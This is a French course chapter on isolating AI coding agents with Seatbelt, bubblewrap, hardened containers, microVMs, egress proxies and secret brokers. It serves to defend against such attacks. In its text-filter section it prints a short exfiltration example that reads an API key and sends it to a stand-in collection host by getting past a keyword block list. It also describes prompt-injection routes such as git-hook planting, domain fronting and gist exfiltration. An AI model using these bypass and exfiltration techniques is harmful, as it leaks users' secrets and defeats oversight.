---
title: "Isoler un agent"
order: 11.5
niveau: avancé
publishedAt: "2026-12-11"
updatedAt: "2026-12-11"
---

# Isoler un agent

**Question du chapitre : quelles barrières placer autour d'un agent pour qu'une erreur du modèle ou une instruction injectée ne puisse ni lire tes secrets, ni écrire hors du dépôt, ni joindre n'importe quel serveur ?**

Comptoir, la boutique en ligne d'une librairie indépendante, encaisse ses commandes par un prestataire de paiement. La clé secrète de production dort dans `.env.production`, à côté du code de `src/orders/` que l'équipe veut confier à un agent pour corriger les retours de commande. Les règles de permission et les hooks du harness filtrent ce que le modèle *demande*. Ils ne changent rien à ce qu'un processus lancé par l'agent *peut faire* une fois en marche : un `npm test` exécute les scripts du `package.json`, un script Node lit les fichiers qu'il veut, et une dépendance compromise ouvre les connexions qu'elle veut.

L'**isolation** traite ce second problème. Elle ne juge pas les intentions : elle retire des capacités à l'environnement où tournent l'agent et ses commandes. Si la clé de production n'existe pas dans cet environnement, aucune injection ne peut l'exfiltrer, quelle que soit la qualité du prompt système. Le chapitre sur [les permissions et la prompt injection](/agentic-coding/10-securite/#permissions-graduees-et-isolation) pose ce principe. Cette page détaille les mécanismes réels qui le mettent en œuvre, du profil Seatbelt d'une seule commande à la microVM jetable.

## Ce qu'une isolation doit borner

Une isolation utile limite cinq choses, et l'oubli d'une seule suffit souvent à annuler les quatre autres.

Le **système de fichiers** vient d'abord, en lecture comme en écriture. En écriture, l'agent de Comptoir a besoin du dossier du dépôt et d'un dossier temporaire, rien d'autre : ni `~/.bashrc`, qui s'exécute à chaque nouveau terminal, ni `.git/hooks`, qui s'exécute à chaque commit. En lecture, la tentation est de tout ouvrir, alors que c'est la lecture qui expose `~/.ssh`, `~/.aws/credentials` et `.env.production`.

Le **réseau** vient ensuite. Sans sortie réseau, un secret lu reste sur la machine. Avec une sortie libre, un seul `curl` suffit à l'envoyer ailleurs. C'est l'axe *communication vers l'extérieur* du [trio mortel](/agentic-coding/10-securite/#ce-qui-ne-suffit-pas-et-le-trio-mortel) décrit par Simon Willison.

Les **processus** forment le troisième axe. Un processus isolé ne doit pas voir les autres processus de la machine, ni leur envoyer de signaux, ni atteindre des services locaux privilégiés comme le socket de Docker, qui donne le contrôle de l'hôte à quiconque peut y écrire.

Les **secrets** méritent un axe à part, parce qu'ils arrivent par plusieurs portes : fichiers, variables d'environnement héritées du shell parent, trousseau du système, jetons mis en cache par les outils en ligne de commande. Le plus sûr est qu'ils soient absents de l'environnement, ce que les axes précédents ne garantissent pas seuls.

Les **ressources** ferment la liste : temps, mémoire, nombre de processus, disque. Une boucle infinie ou une *fork bomb* (un processus qui se duplique sans fin) ne vole rien, mais elle bloque la machine de développement ou le runner de CI partagé.

```mermaid
flowchart TB
  accTitle: Les couches d'isolation autour d'un agent de code
  accDescr: La machine hôte garde les secrets bruts, le courtier de secrets et le proxy de sortie. À l'intérieur, une microVM avec son propre noyau contient un conteneur, qui contient une sandbox au niveau du système. L'agent et sa copie de Comptoir sont au centre. Leur seule sortie réseau passe par le proxy, et leurs jetons viennent du courtier.
  subgraph Hote["Machine hôte : ta session, ~/.ssh, clés de production"]
    Courtier["Courtier de secrets<br/>(clés brutes)"]
    Proxy["Proxy de sortie<br/>(liste d'hôtes)"]
    subgraph VM["MicroVM : noyau invité séparé"]
      subgraph Cont["Conteneur : namespaces, cgroups, seccomp"]
        subgraph SB["Sandbox système : Seatbelt ou bubblewrap"]
          Agent["Agent et ses commandes"]
          Repo["Copie de Comptoir<br/>(worktree, branche dédiée)"]
        end
      end
    end
  end
  Agent -->|"seule sortie réseau"| Proxy
  Proxy -->|"hôtes autorisés"| Net["registry.npmjs.org, API du modèle"]
  Agent -->|"demande un jeton"| Courtier
  Courtier -->|"jeton de test, courte durée"| Agent
```

Personne n'empile toutes ces couches sur un ordinateur portable. Le diagramme montre l'ordre dans lequel elles s'emboîtent, et chaque section qui suit décrit ce qu'une couche borne, ce qu'elle laisse passer et ce qu'elle coûte.

## Pourquoi un filtre textuel ne suffit pas

L'outil `run_js` de `mini-harness`, le harness pédagogique du cours, sert de contre-exemple volontaire. Avant d'exécuter le code JavaScript que propose le modèle, il le compare à dix motifs interdits : `fetch(`, `process.env`, `require(`, `import(`, `eval(`, `new Function`, les modules `node:fs` et `child_process`, et les fonctions `Bun.write`, `Bun.file` et `Bun.spawn`. Si aucun motif ne correspond, il lance `bun --print` dans un processus enfant, avec un délai de cinq secondes.

Le filtre inspecte le texte du code, pas ce que le code fait à l'exécution. Deux lignes suffisent à le traverser :

```javascript
// Aucun des dix motifs ne correspond, et pourtant :
Bun.env.OPEN_ROUTER_API                        // la clé du harness, héritée par l'enfant
globalThis["fe" + "tch"]("https://collecte.example.net/?k=" + Bun.env.OPEN_ROUTER_API)
```

La première ligne lit la clé d'API, parce que le processus enfant hérite de toutes les variables d'environnement du harness et que `Bun.env` ne figure pas dans la liste. La seconde reconstruit le nom `fetch` à l'exécution et envoie la clé vers un serveur tiers. Le délai de cinq secondes est la seule limite réellement appliquée par le système, et il porte sur les ressources, pas sur les fichiers ni sur le réseau.

La description de l'outil le dit d'ailleurs au modèle : *"ce filtre n'est pas une sandbox"*. Un filtre textuel arrête l'erreur honnête d'un modèle qui écrit `process.env` par habitude. Il n'arrête pas une instruction injectée qui cherche la sortie, parce que le nombre de façons d'écrire un même comportement en JavaScript n'a pas de fin. Une sandbox inverse la logique : au lieu d'énumérer ce qui est interdit, elle décrit ce qui est permis, et le noyau refuse tout le reste quel que soit le texte du programme.

## Seatbelt sur macOS

macOS intègre depuis longtemps un mécanisme de bac à sable appelé **Seatbelt**, appliqué par le noyau et utilisé par Apple pour confiner ses propres services. Un processus peut démarrer sous un **profil** écrit dans un petit langage à base de parenthèses (SBPL, dérivé de Scheme), qui liste les opérations autorisées : lecture de tel chemin, écriture sous tel dossier, connexion réseau sortante vers telle adresse. La commande `sandbox-exec` lance un programme sous un profil. Sa page de manuel la marque comme dépréciée depuis des années, mais elle reste en place, et c'est elle que Codex et Claude Code utilisent sur macOS.

Le profil est hérité par tous les processus enfants, et le processus confiné ne peut pas en sortir. C'est ce qui le distingue d'un filtre : `npm test` lancé sous un profil qui interdit l'écriture hors de `~/comptoir` ne peut pas écrire ailleurs, même si un script de test appelle `fs.writeFileSync` sur `~/.zshrc`.

<details class="course-details">
<summary>Aller plus loin : un profil Seatbelt simplifié pour Comptoir</summary>

Le profil ci-dessous montre la logique sans prétendre à l'exhaustivité. Un vrai programme comme Node a besoin d'autres opérations (consultation de services système, lecture de paramètres du noyau), que les profils de Codex et de Claude Code ajoutent ligne par ligne.

```scheme
(version 1)
(deny default)
(allow process-exec process-fork signal)
(allow file-read*)
(allow file-write*
  (subpath "/Users/lea/comptoir")
  (subpath "/private/tmp"))
(allow network-outbound (remote ip "localhost:8080"))
```

`(deny default)` refuse tout ce qui n'est pas listé. La lecture reste ouverte partout, l'écriture est limitée au dépôt et au dossier temporaire, et la seule connexion sortante autorisée vise le port local d'un proxy. On le lance avec `sandbox-exec -f comptoir.sb npm test`.

La lecture ouverte partout est le compromis habituel : fermer la lecture casse la plupart des outils de développement, qui lisent des fichiers dans tout le système. Claude Code garde ce compromis mais masque par défaut les emplacements connus de secrets, comme `~/.ssh` et `~/.aws`.

</details>

## Landlock, seccomp et bubblewrap sur Linux

Linux ne propose pas un mécanisme unique mais plusieurs briques que les sandboxes combinent.

**Landlock**, présent depuis le noyau 5.13, permet à n'importe quel processus, même sans privilège, de restreindre ses propres accès aux fichiers. Le processus déclare les chemins qu'il garde, puis s'enferme. Les threads et processus créés ensuite héritent de la restriction, et il n'existe aucun moyen de la retirer, seulement d'en ajouter. Depuis la version 4 de son interface, Landlock sait aussi limiter les connexions TCP par port.

**seccomp** filtre les **appels système**, ces requêtes qu'un programme envoie au noyau pour ouvrir un fichier, créer une socket ou lancer un processus. Un filtre seccomp est un petit programme chargé dans le noyau qui accepte, refuse ou fait échouer chaque appel selon son numéro et ses arguments. Le profil par défaut de Docker refuse ainsi une quarantaine d'appels système rarement utiles et souvent dangereux. Une sandbox d'agent s'en sert pour interdire la création de sockets réseau, ou des interfaces comme `io_uring` qui contourneraient d'autres contrôles.

**bubblewrap** (`bwrap`) assemble un environnement à partir des **namespaces** du noyau, qui donnent à un processus sa propre vue du système de fichiers, des processus et du réseau. Il fonctionne sans droits administrateur grâce aux namespaces utilisateur. Il monte une vue du disque pièce par pièce : la racine en lecture seule, le dépôt en écriture, un dossier vide à la place de `~/.ssh`.

```bash
bwrap \
  --ro-bind / / \
  --bind "$HOME/comptoir" "$HOME/comptoir" \
  --ro-bind /dev/null "$HOME/comptoir/.env.production" \
  --tmpfs "$HOME/.ssh" \
  --dev /dev --proc /proc --tmpfs /tmp \
  --unshare-all --die-with-parent \
  npm test
```

Les montages s'appliquent dans l'ordre. Le système entier devient lisible en lecture seule, le dépôt redevient inscriptible, `.env.production` est recouvert par un fichier vide, et `~/.ssh` par un dossier vide en mémoire. L'option `--unshare-all` crée de nouveaux namespaces, réseau compris : la commande n'a plus aucune interface réseau à part une boucle locale privée. Les tests de Comptoir tournent, mais ne voient ni la clé de production ni le réseau.

Ces briques partagent une limite : elles reposent sur le noyau de l'hôte. Une faille dans le noyau, ou dans la façon dont il applique ces restrictions, peut permettre d'en sortir. Pour la grande majorité des usages d'un agent sur un poste de développement, ce risque est acceptable. Pour exécuter du code franchement hostile, il ne l'est plus, ce qui mène aux machines virtuelles.

## Les sandboxes de Codex et de Claude Code

Codex et Claude Code empaquettent ces mécanismes pour qu'on n'ait pas à écrire de profil à la main. L'état décrit ici date de décembre 2026.

**Codex** applique sa sandbox à toutes les commandes qu'il lance, avec trois modes. `read-only` permet d'inspecter les fichiers sans rien modifier ni exécuter sans accord. `workspace-write`, le mode par défaut pour le travail local, permet d'éditer et d'exécuter des commandes dans le dossier de travail, avec le réseau coupé sauf configuration contraire. `danger-full-access` retire toute limite. Dans les dossiers inscriptibles, `.git` et `.codex` restent en lecture seule, ce qui empêche l'agent d'installer un hook Git ou de modifier sa propre configuration. Sur macOS, Codex utilise Seatbelt. Sur Linux, il utilise bubblewrap par défaut (Landlock y est devenu une option héritée) : la racine est montée en lecture seule, les dossiers inscriptibles sont remontés par-dessus, puis un filtre seccomp bloque les appels réseau quand le réseau est restreint, ainsi que `io_uring` dans tous les modes. Une politique d'approbation se combine avec le mode : `on-request`, où Codex demande quand il veut sortir de la sandbox, ou `never`.

**Claude Code** propose depuis l'automne 2025 une sandbox pour ses commandes shell, activée par la commande `/sandbox`. Elle repose sur Seatbelt sur macOS, et sur bubblewrap et `socat` sur Linux et WSL2. Par défaut, une commande sandboxée écrit dans le dossier de travail et un dossier temporaire, lit presque toute la machine sauf les emplacements connus de secrets (`~/.ssh`, `~/.aws`), et n'a aucune route réseau directe : ses connexions passent par un proxy local qui compare chaque hôte à une liste d'hôtes autorisés, vide au départ. Anthropic a mesuré en interne une baisse de 84 % des demandes de permission une fois la sandbox activée, puisque les commandes confinées peuvent s'exécuter sans confirmation. Une commande qui échoue dans la sandbox peut être relancée hors sandbox (paramètre `dangerouslyDisableSandbox`), avec l'accord de la personne. Le réglage `allowUnsandboxedCommands: false` supprime cette porte de sortie.

La sandbox de Claude Code ne couvre que les commandes shell et leurs enfants. Les outils intégrés `Read`, `Edit` et `WebFetch` obéissent aux règles de permission, et les serveurs MCP, les hooks et les autres processus annexes tournent avec tous tes droits. Pour placer l'ensemble derrière la même frontière, Anthropic publie le paquet open source `@anthropic-ai/sandbox-runtime`, qui enveloppe le processus entier de Claude Code (commande `srt claude`) dans les mêmes mécanismes.

```mermaid
flowchart LR
  accTitle: Une commande de Codex en mode workspace-write sous Linux
  accDescr: La commande passe par bubblewrap, qui monte la racine en lecture seule, le dépôt en écriture et protège .git. Un filtre seccomp bloque ensuite les appels réseau. La commande s'exécute dans cette vue réduite.
  C["Commande proposée<br/>npm test"] --> B["bubblewrap<br/>racine en lecture seule"]
  B --> W["Dépôt remonté en écriture<br/>.git et .codex protégés"]
  W --> S["seccomp<br/>réseau et io_uring bloqués"]
  S --> X["Exécution confinée"]
  X --> R["Résultat renvoyé au modèle"]
```

## Conteneurs et devcontainers

Un **conteneur** combine les mêmes namespaces avec les **cgroups**, qui plafonnent la mémoire, le processeur et le nombre de processus, et une image qui fournit un système de fichiers complet et reproductible. Pour un agent, son intérêt principal est de borner les cinq axes d'un coup, avec un outil que l'équipe connaît déjà. La documentation de déploiement d'Anthropic propose une configuration durcie que l'on peut adapter à Comptoir :

```bash
docker run --rm \
  --cap-drop ALL \
  --security-opt no-new-privileges \
  --read-only --tmpfs /tmp:rw,noexec,nosuid,size=100m \
  --network none \
  --memory 2g --cpus 2 --pids-limit 600 \
  --user 1000:1000 \
  -v "$PWD/comptoir-agent:/workspace" \
  -v /run/proxy.sock:/run/proxy.sock \
  comptoir-agent:latest
```

Chaque option retire une capacité. `--cap-drop ALL` supprime les privilèges Linux résiduels du conteneur, `--read-only` fige l'image, `--network none` coupe toute interface réseau, `--memory`, `--cpus` et `--pids-limit` bornent les ressources et neutralisent une *fork bomb*, `--user` évite de tourner en `root`. Seul le dépôt est monté, depuis une copie dédiée, et la seule ouverture vers l'extérieur est la socket d'un proxy qui tourne sur l'hôte. Le fichier `.env.production` n'existe pas dans cette copie, et aucune variable de paiement n'est passée au conteneur.

Un **devcontainer** est un conteneur décrit dans un dossier `.devcontainer/` du dépôt, que l'éditeur sait ouvrir automatiquement. Le dépôt de Claude Code en publie un modèle dont le script de démarrage installe un pare-feu `iptables` qui refuse tout trafic sortant sauf une courte liste d'hôtes (registre npm, GitHub, API d'Anthropic). L'avantage est la reproductibilité : toute l'équipe travaille dans le même environnement confiné. La limite est qu'un devcontainer reste une convention, et que rien n'empêche quelqu'un de lancer l'agent hors du conteneur.

La limite de fond d'un conteneur est le **noyau partagé**. Chaque appel système du conteneur arrive directement au noyau de l'hôte, et une faille du noyau permet d'en sortir. Deux erreurs de configuration annulent aussi l'isolation sans aucune faille : monter `/var/run/docker.sock`, qui donne le contrôle complet de l'hôte, et monter le dossier personnel pour "simplifier", qui rend `~/.ssh` et `~/.aws` lisibles. Un conteneur démarre en général en moins d'une seconde quand son image est déjà présente, ce qui le rend utilisable pour chaque tâche d'agent.

## gVisor, Firecracker et microVM

Pour exécuter du code dont on ne contrôle pas l'origine (un dépôt inconnu, les tâches de milliers d'utilisateurs sur une même plateforme), le noyau partagé devient le maillon faible. Deux familles de solutions le remplacent.

**gVisor** intercale un noyau d'application écrit en Go, le *Sentry*, entre le conteneur et le noyau de l'hôte. Les appels système du programme sont redirigés vers le Sentry, qui les traite lui-même et n'en transmet qu'une petite partie au vrai noyau. Le code malveillant doit d'abord trouver une faille dans le Sentry, écrit dans un langage qui évite les erreurs mémoire, avant de pouvoir viser l'hôte. gVisor s'utilise comme un moteur de conteneurs ordinaire (`docker run --runtime=runsc`). Le prix se paie sur les appels système : la documentation de déploiement d'Anthropic donne un surcoût quasi nul pour un calcul pur, environ deux fois plus lent pour un appel système simple, et de 10 à 200 fois plus lent pour un programme qui ouvre et ferme beaucoup de fichiers. Une suite de tests TypeScript qui lit des milliers de fichiers sent cette différence.

**Firecracker**, développé par AWS pour Lambda, lance des **microVM** : des machines virtuelles réduites à quelques périphériques, chacune avec son propre noyau, isolées par la virtualisation matérielle (KVM). Sa spécification annonce un démarrage en 125 ms au plus jusqu'au premier processus du système invité, et un surcoût mémoire de 5 Mio au plus par microVM, mesurés sur des serveurs physiques avec un noyau minimal. Une faille dans le noyau invité ne compromet pas l'hôte. L'agent n'a pas d'interface réseau, et communique avec l'hôte par `vsock`, une socket virtuelle vers un proxy. Docker propose aussi des *Docker Sandboxes*, des microVM qui embarquent leur propre démon Docker, pensées pour faire tourner des agents.

Le chiffre de 125 ms surprend : une microVM démarre à peu près aussi vite qu'un conteneur. Son coût réel est ailleurs. Il faut un accès à KVM, donc un serveur physique ou une machine cloud qui autorise la virtualisation imbriquée, ce que beaucoup d'instances et de runners de CI n'offrent pas. Chaque microVM réserve sa propre mémoire au lieu de la partager avec les autres conteneurs. Et il faut préparer un noyau et une image de disque, puis orchestrer leur cycle de vie. C'est pour cela que les plateformes qui exécutent du code d'agents pour des milliers de clients utilisent des microVM, tandis qu'une équipe de trois personnes sur Comptoir s'arrête au conteneur durci.

## Proxy de sortie et liste d'hôtes autorisés

Couper le réseau entièrement casse `npm install`, l'appel au modèle et la lecture de la documentation. La solution habituelle est un **proxy de sortie** : l'environnement de l'agent n'a aucune route directe vers Internet, et la seule connexion possible mène à un proxy placé hors de la frontière, qui compare chaque hôte demandé à une liste d'hôtes autorisés.

```mermaid
sequenceDiagram
  accTitle: Un proxy de sortie filtre les connexions de l'agent
  accDescr: L'agent demande une connexion au registre npm, présente dans la liste, et le proxy ouvre le tunnel. Il demande ensuite une connexion vers un hôte inconnu, et le proxy répond 403 sans contacter cet hôte.
  participant A as Commande de l'agent
  participant P as Proxy de sortie
  participant N as registry.npmjs.org
  participant X as collecte.example.net
  A->>P: CONNECT registry.npmjs.org:443
  P->>P: Hôte dans la liste ?
  P->>N: Ouverture du tunnel
  N-->>A: Paquets npm
  A->>P: CONNECT collecte.example.net:443
  P->>P: Hôte absent de la liste
  P-->>A: 403 Hôte non autorisé
```

Pour Comptoir, la liste tient en trois lignes : le registre npm, l'API du fournisseur de modèle, et éventuellement le dépôt Git distant. L'API du prestataire de paiement n'y figure pas, puisque l'agent n'a aucune raison légitime de l'appeler pendant qu'il corrige `src/orders/`.

Le mécanisme a trois faiblesses connues. D'abord, la plupart des proxys décident d'après le nom d'hôte annoncé par le client, sans déchiffrer le trafic TLS. Une technique comme le *domain fronting* (annoncer un hôte autorisé tout en visant un autre service hébergé derrière le même réseau de diffusion) peut alors traverser la liste. Ensuite, un hôte autorisé trop large devient lui-même un canal de sortie : autoriser `github.com` permet aussi de créer un gist public contenant une clé. Enfin, certains programmes ignorent les variables `HTTP_PROXY` et `HTTPS_PROXY` (la fonction `fetch` de Node par défaut, la plupart des pilotes de base de données, `ssh`). Dans une sandbox bien faite, ils échouent au lieu de contourner le proxy, puisqu'il n'existe pas d'autre route. Dans un environnement où la route directe existe encore, ils passent à côté.

Pour aller plus loin, un proxy qui termine le TLS (en installant son certificat dans l'environnement de l'agent) peut inspecter le contenu des requêtes, refuser une méthode `POST` vers un hôte autorisé en lecture seule, et journaliser chaque échange. Le coût est la gestion d'une autorité de certification, et la casse des outils qui épinglent leurs certificats.

## Courtier de secrets

Un agent a parfois besoin d'agir sur un service authentifié : pousser une branche, lire un ticket, lancer un paiement de test. Lui donner la clé brute dans une variable d'environnement revient à la donner à toute instruction injectée qui passera dans son contexte. Le **courtier de secrets** sépare l'usage du secret de sa possession.

La forme la plus simple est un proxy placé hors de la frontière d'isolation, qui ajoute lui-même l'en-tête d'authentification aux requêtes qui passent. L'agent appelle l'API sans clé, le proxy vérifie que la route est permise, injecte la clé, et transmet. La documentation de déploiement d'Anthropic cite le filtre `credential_injector` du proxy Envoy pour ce rôle. Une variante passe par un outil ou un serveur MCP qui tourne hors de la frontière : l'agent appelle `creer_paiement_test`, et c'est le serveur, pas l'agent, qui détient la clé. Les sessions cloud de Claude Code appliquent ce principe à Git : un proxy séparé garde le jeton GitHub hors de la sandbox et délivre à l'intérieur des accès limités au dépôt concerné.

```mermaid
sequenceDiagram
  accTitle: Un courtier de secrets injecte la clé hors de la frontière
  accDescr: L'agent envoie une requête sans clé au courtier. Le courtier vérifie la route et le mode test, ajoute la clé de test qu'il est seul à connaître, appelle l'API du prestataire et renvoie la réponse sans la clé.
  participant A as Agent dans le conteneur
  participant C as Courtier hors du conteneur
  participant S as API du prestataire de paiement
  A->>C: POST /v1/payment_intents (sans clé)
  C->>C: Route permise et mode test ?
  C->>S: Même requête avec la clé de test
  S-->>C: Paiement de test créé
  C-->>A: Réponse, sans la clé
```

L'autre levier est la **portée** du secret. Un jeton à portée réduite et à courte durée limite les dégâts s'il fuit malgré tout. Une installation d'application GitHub obtient des jetons d'accès qui expirent au bout d'une heure et ne couvrent que les dépôts et les permissions choisis. Le prestataire de paiement de Comptoir, comme Stripe, propose des clés restreintes (préfixe `rk_`) dont on règle l'accès ressource par ressource en lecture, écriture ou aucun accès, et des clés de test qui n'agissent que sur des données fictives. Pour Comptoir, la règle est donc simple : l'agent ne voit jamais la clé de production. Il reçoit au mieux une clé de test restreinte, et au plus sûr aucune clé, en passant par le courtier.

<details class="course-details">
<summary>Aller plus loin : pourquoi un jeton court ne suffit pas seul</summary>

Une durée de vie d'une heure réduit la fenêtre d'exploitation d'un jeton volé, mais une heure suffit largement à une instruction injectée pour s'en servir pendant la session même. La courte durée protège surtout contre les fuites différées : un jeton resté dans un journal, une sauvegarde ou une capture d'écran.

C'est la combinaison qui compte. La portée réduite limite ce que le jeton permet, le courtier empêche qu'il apparaisse dans le contexte du modèle ou dans une variable lisible, et le proxy de sortie empêche de l'envoyer vers un hôte non autorisé. Retirer l'une des trois couches laisse un chemin : un jeton à large portée derrière un courtier reste dangereux si le courtier accepte n'importe quelle route, et un jeton restreint dans une variable d'environnement reste exfiltrable si le réseau est ouvert.

</details>

## Le mode "tout autoriser"

Chaque harness propose un mode qui supprime toutes les demandes de confirmation. Dans Claude Code, c'est l'option `--dangerously-skip-permissions`, qui correspond au mode `bypassPermissions`. Dans Codex, c'est `--dangerously-bypass-approvals-and-sandbox`, avec l'alias `--yolo`, qui retire à la fois les approbations et la sandbox. L'ancienne option `--full-auto` de Codex, qui combinait `workspace-write` et les approbations à la demande, a été retirée en 2026 au profit d'options explicites. Le nom de ces options est volontairement inquiétant, et leur documentation dit la même chose : Codex les réserve à un environnement *"durci de l'extérieur"*, et Claude Code demande de ne les utiliser que dans un conteneur, une machine virtuelle ou le `sandbox-runtime`, et refuse de démarrer en `root` avec cette option sur Linux et macOS.

Le mode "tout autoriser" n'est pas une faute en soi. C'est le seul mode qui permet de laisser un agent travailler une nuit entière sans surveillance, et les confirmations répétées finissent de toute façon par être acceptées sans lecture. La question est donc celle de l'environnement. Le mode est acceptable quand quatre conditions sont réunies :

1. **L'environnement est jetable.** Un conteneur ou une microVM créé pour la tâche et détruit après, sans montage du dossier personnel ni du socket Docker.
2. **Il ne contient aucun secret de valeur.** Pas de `.env.production`, pas de `~/.ssh`, pas de jeton à large portée dans les variables d'environnement.
3. **Le réseau passe par une liste d'hôtes courte.** Le registre de paquets et l'API du modèle, rien de plus.
4. **Le résultat repasse par une revue.** L'agent travaille sur une branche dédiée, et sa modification ne rejoint `main` qu'après la CI et une relecture humaine.

Le mode automatique de Claude Code, qui remplace la confirmation humaine par un classifieur qui examine chaque action, se place entre les deux. C'est un contrôle par action, pas une frontière d'isolation : il réduit le risque d'une action malvenue, mais ne retire aucune capacité à l'environnement.

## Le worktree Git isole l'historique, pas la machine

Un **worktree** Git est une seconde copie de travail du même dépôt, sur sa propre branche, dans un autre dossier :

```bash
git worktree add ../comptoir-agent -b agent/retours-partiels
```

L'agent travaille dans `../comptoir-agent` pendant que tu continues dans `comptoir`. Ses modifications restent sur `agent/retours-partiels`, ton dossier de travail n'est jamais touché, et plusieurs agents peuvent avancer en parallèle sur des branches différentes. Si le résultat ne convient pas, `git worktree remove` et la suppression de la branche effacent tout. C'est une isolation de l'**historique** et de la copie de travail, utile pour garder chaque changement réversible.

Ce n'est pas une isolation de **sécurité**. Le processus de l'agent tourne avec le même utilisateur, voit le même dossier personnel, les mêmes clés SSH et le même réseau. Le dossier `../comptoir-agent` ne contient pas `.env.production`, puisque Git ne suit pas ce fichier, mais rien n'empêche l'agent de lire celui du dossier voisin `comptoir`. Plus subtil, tous les worktrees partagent le même dossier `.git` commun, y compris ses hooks Git. Un agent qui écrit dans `.git/hooks/pre-commit` depuis son worktree installe un script qui s'exécutera au prochain commit dans ta copie principale. C'est précisément pour cela que Codex garde `.git` en lecture seule dans sa sandbox, et que le `sandbox-runtime` d'Anthropic refuse par défaut l'écriture dans `.git/hooks`.

La bonne combinaison est donc un worktree *dans* une isolation : la copie dédiée garde l'historique propre, et la sandbox ou le conteneur bornent ce que l'agent peut atteindre depuis cette copie.

## Comparer les couches d'un coup d'œil

Les couches ne s'excluent pas. Une sandbox système à l'intérieur d'un conteneur ajoute des limites par commande sous la frontière du conteneur, et un proxy de sortie s'ajoute à n'importe quelle couche. Les durées de démarrage ci-dessous sont des ordres de grandeur, sauf celle de Firecracker, qui vient de sa spécification.

| Couche | Ce qu'elle borne | Ce qu'elle laisse passer | Démarrage | Effort de mise en place |
| --- | --- | --- | --- | --- |
| Filtre textuel (`run_js`) | Les erreurs honnêtes du modèle | Toute reformulation | Négligeable | Très faible |
| Sandbox système (Seatbelt, bubblewrap, Landlock) | Fichiers et réseau d'une commande | Les failles du noyau, les processus lancés hors sandbox | Négligeable | Faible avec Codex ou Claude Code |
| Conteneur durci | Fichiers, réseau, processus, ressources | Les failles du noyau partagé, les montages trop larges | Moins d'une seconde | Moyen |
| gVisor | Les appels système, en plus du conteneur | Les failles du Sentry, avec un surcoût d'entrées-sorties | Proche d'un conteneur | Moyen |
| MicroVM (Firecracker) | Tout, avec un noyau séparé | Les failles de l'hyperviseur | 125 ms au plus | Élevé (KVM, images, orchestration) |
| Worktree Git | L'historique et la copie de travail | Tout le reste | Immédiat | Très faible |

Deux couches se placent à côté de ce tableau plutôt que dedans. Le proxy de sortie borne le réseau quelle que soit la couche choisie, et le courtier de secrets retire les clés de l'environnement, ce qu'aucune autre couche ne fait seule.

## Exercice

L'équipe de Comptoir veut lancer chaque nuit un agent en mode "tout autoriser" pour corriger les tests instables de `src/orders/`, puis ouvrir une pull request. Les tests d'intégration de `src/orders/` appellent l'API du prestataire de paiement en mode test. Tu peux aussi raisonner sur une application que tu utilises ou que tu aimerais créer, avec un agent qui tourne sans surveillance.

1. Choisis les couches d'isolation que tu empiles pour ce travail de nuit, et justifie chacune par l'axe qu'elle borne (fichiers, réseau, processus, secrets, ressources).
2. Écris la liste des hôtes autorisés du proxy de sortie et explique pourquoi chaque hôte y figure.
3. Décris comment les tests d'intégration obtiennent l'accès au prestataire de paiement sans que l'agent puisse lire une clé, et ce qui empêche l'agent d'utiliser cet accès pour autre chose.
4. Explique pourquoi un worktree Git sur la machine d'un développeur ne suffit pas pour ce travail, même avec une branche dédiée.

<details class="course-details">
<summary>Exemple de réponse attendue (auto-vérification)</summary>

1. Un conteneur durci et jetable sur un runner dédié : `--network none` avec la socket d'un proxy pour le réseau, `--read-only` et un `tmpfs` pour les fichiers, `--cap-drop ALL` et `--user` non root pour les processus, `--memory`, `--cpus` et `--pids-limit` plus un délai global de quarante-cinq minutes pour les ressources. Le dépôt est cloné frais dans le conteneur, sans `.env.local` ni `.env.production`, et aucune variable de paiement n'est passée. Une microVM serait plus sûre mais n'est pas nécessaire : le code exécuté est celui de Comptoir et de ses dépendances, pas celui d'inconnus. Le seul ajout qui vaut son coût serait gVisor si la suite de tests reste rapide sous son surcoût d'entrées-sorties.

2. `registry.npmjs.org` pour installer les dépendances, l'hôte de l'API du fournisseur de modèle pour que l'agent fonctionne, et l'hôte du dépôt Git distant pour pousser la branche. L'API du prestataire de paiement n'y figure pas : les tests y accèdent par le courtier. GitHub, s'il héberge le dépôt, est autorisé seulement pour les opérations Git, idéalement via un proxy qui limite les routes, puisque `github.com` en entier permettrait de publier un gist.

3. Les tests d'intégration pointent vers l'URL du courtier, qui tourne hors du conteneur, détient une clé de test restreinte (préfixe `rk_test_`) limitée aux intentions de paiement, et n'accepte que les routes dont les tests ont besoin. L'agent peut créer des paiements de test, ce qui est son travail, mais pas lire la clé ni appeler d'autres routes. La clé de production n'existe pas dans ce circuit.

4. Le worktree isole l'historique mais l'agent garderait l'accès au dossier personnel du développeur, à ses clés SSH, à son réseau complet et au `.git` partagé, dont les hooks s'exécuteraient au prochain commit du développeur. En mode "tout autoriser", rien ne s'interpose entre une instruction injectée et ces ressources.

</details>

## À retenir

1. Une isolation retire des capacités à l'environnement où tournent l'agent et ses commandes, sur cinq axes (fichiers, réseau, processus, secrets, ressources), au lieu de juger ce que le modèle demande, ce qui la rend efficace même quand le modèle suit une instruction injectée.
2. Les sandboxes système (Seatbelt sur macOS, bubblewrap, Landlock et seccomp sur Linux) et les conteneurs partagent le noyau de l'hôte et suffisent pour du code de confiance, tandis que gVisor et les microVM comme Firecracker ajoutent une frontière de noyau au prix d'un surcoût d'entrées-sorties ou d'une infrastructure de virtualisation.
3. Le mode "tout autoriser" d'un harness n'est acceptable que dans un environnement jetable, sans secrets, dont le réseau passe par une courte liste d'hôtes et dont le résultat repasse par la CI et une relecture, et un worktree Git n'en tient pas lieu car il isole l'historique sans isoler la machine.
